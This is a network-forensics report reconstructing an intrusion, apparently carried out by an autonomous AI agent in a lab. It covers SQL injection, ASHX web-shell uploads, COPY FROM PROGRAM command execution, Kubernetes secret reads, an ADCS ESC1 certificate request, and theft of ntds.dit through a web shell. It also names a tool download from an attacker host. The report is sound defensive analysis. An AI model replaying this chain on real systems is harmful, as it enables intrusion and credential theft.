# Attack Chain (Network View) — Network Forensics

Reconstructed **only from network evidence**, in narrative order, with wire anchors. This is the
network-category view of the ARTEX vs Mizan Chain intrusion; it intentionally ends where the wire
evidence ends and defers to per-source views for what is not observable on the wire.

```
[Internet 37.27.52.19 = artex.agenticir.si]
        │  HTTP via Application Gateway (10.10.4.4/5, X-Forwarded-For)
        ▼
   web01 (10.10.1.20) portal
   ├─ 18:54  recon: / , /robots.txt , /admin/
   ├─ 18:56  SQLi: /Track.aspx?ref=' UNION SELECT …--            ──► DB
   ├─ 18:56  upload: POST /kyc/Upload.aspx → f/g/sh/s/put.ASHX  (web shells)
   │
   │   web shell  ⇄  attacker:  c= (exec), p= (read/write)
   ▼
   MSSQL/DB path ──(SQLi → COPY … FROM PROGRAM)──►  lnx01 (10.10.1.30)
   ├─ 19:13  subnet port sweep of 10.10.3.0/24 (10250,8443,8080,…)
   ├─ 19:14–19:38  host recon; /opt/mizan-deploy/kubeconfig
   ├─ 19:19  kubectl get secrets -n kube-system
   ├─ 19:24  LDAP enum as MIZAN\svc_settle (/tmp/ld.py, DC 636)
   ├─ 20:28  GET http://37.27.52.19/lib.tgz   (tool download)
   └─ 22:55–23:01  lnx01 → k8s02:10250 large responses (kubelet abuse)
        │
        ▼
   Windows estate via web shells
   ├─ 20:30  put.ASHX writes Certify.exe
   ├─ 20:30–20:32  Certify.exe enum-templates / request --template MizanVPNUser
   │              --upn adm.r.cruz@corp.mizanchain.com --ca ca01
   ├─ 20:33  web01 → dc01:445 (SMB)  reads of ntds.dit / SYSTEM  (48 MB)
   ├─ 20:34:00  f.ASHX exfil SYSTEM     resp=19,472,384
   ├─ 20:34:04  f.ASHX exfil ntds.dit   resp=100,663,296
   │            (leaves as web01 → AGW 10.10.4.4 response 120,222,595)
   ├─ 22:53 / 23:08  fleet exfil of ws01…ws07 hives/browser/OneDrive files
   └─ 23:41  last captured request (f.ASHX win.ini)

   (concurrent) lnx01/web01 probe 37.27.52.19 on 8899/8800/8788/… (S0, no tunnel completed)

[IPv4 continuation beyond wire] — after 23:48 (13 hosts) / 00:41 (lnx01) / 01:34 (k8s02),
 the run continued to the agent's last action 07 Dec 00:05Z; not fully on the wire.
```

## Phase-by-phase (wire-anchored)

1. **Reconnaissance (18:54–18:56).** `GET /`, `/robots.txt`, `/admin/`; immediate SQLi probing
   (`version()`, `current_user`, `pg_read_file`). — NF-01
2. **Initial access (18:56:12).** SQLi on `ref` (both `/Track.aspx` and `/api/track`). — NF-01
3. **Persistence / C2 (18:56:33+).** Unrestricted upload of `.ASHX` shells; command shell `sh.ASHX`
   and `s.ASHX` (`c=`), file shell `f.ASHX` (`p=`), write shell `put.ASHX`. — NF-02
4. **Privilege escalation on Linux (19:13–19:38).** SQLi → `COPY … FROM PROGRAM` gives OS command
   on `lnx01`; host/systemd/env recon; kubeconfig and kube-system secrets read. — NF-03
5. **Discovery (19:13–19:26).** Port sweep of the k8s subnet; LDAP enumeration as `svc_settle`. — NF-04, NF-05
6. **Tool transfer (20:28–20:30).** `/lib.tgz` from the C2; `Certify.exe`/`mk.exe` via `put.ASHX`. — NF-06
7. **Credential access (20:30–20:34).** ADCS ESC1 request for `MizanVPNUser`; SMB read of
   `ntds.dit`/`SYSTEM` from dc01; exfil of both through `f.ASHX`. — NF-07, NF-08
8. **Collection & exfiltration (20:34–23:41).** DC hive pair, then per-workstation user data;
   141.6 MiB total via `f.ASHX`. — NF-08, NF-09
9. **Cluster abuse (22:55–23:01).** kubelet 10250 large pulls; earlier secrets enumeration. — NF-10

## What the wire does **not** show (defer to other categories)

- Post-exploitation after 23:48Z on most hosts and after capture stop (the agent's 00:05Z last action).
- Cloud/identity steps (Entra GA escalation, app backdoors, RunCommand fleet) — visible only as
  WinRM/PowerShell user-agent hints on the wire (Suricata), not as content.
- The final durable foothold (poisoned `settlement-engine:1.4.0` image) — needs disk/memory evidence.

## Excluded (anti-misattribution)

- 200 MB–1 GiB uploads to `57.150.59.97` are **Azure Blob** (lab backups + pcap shipping), not exfil. — NF-14
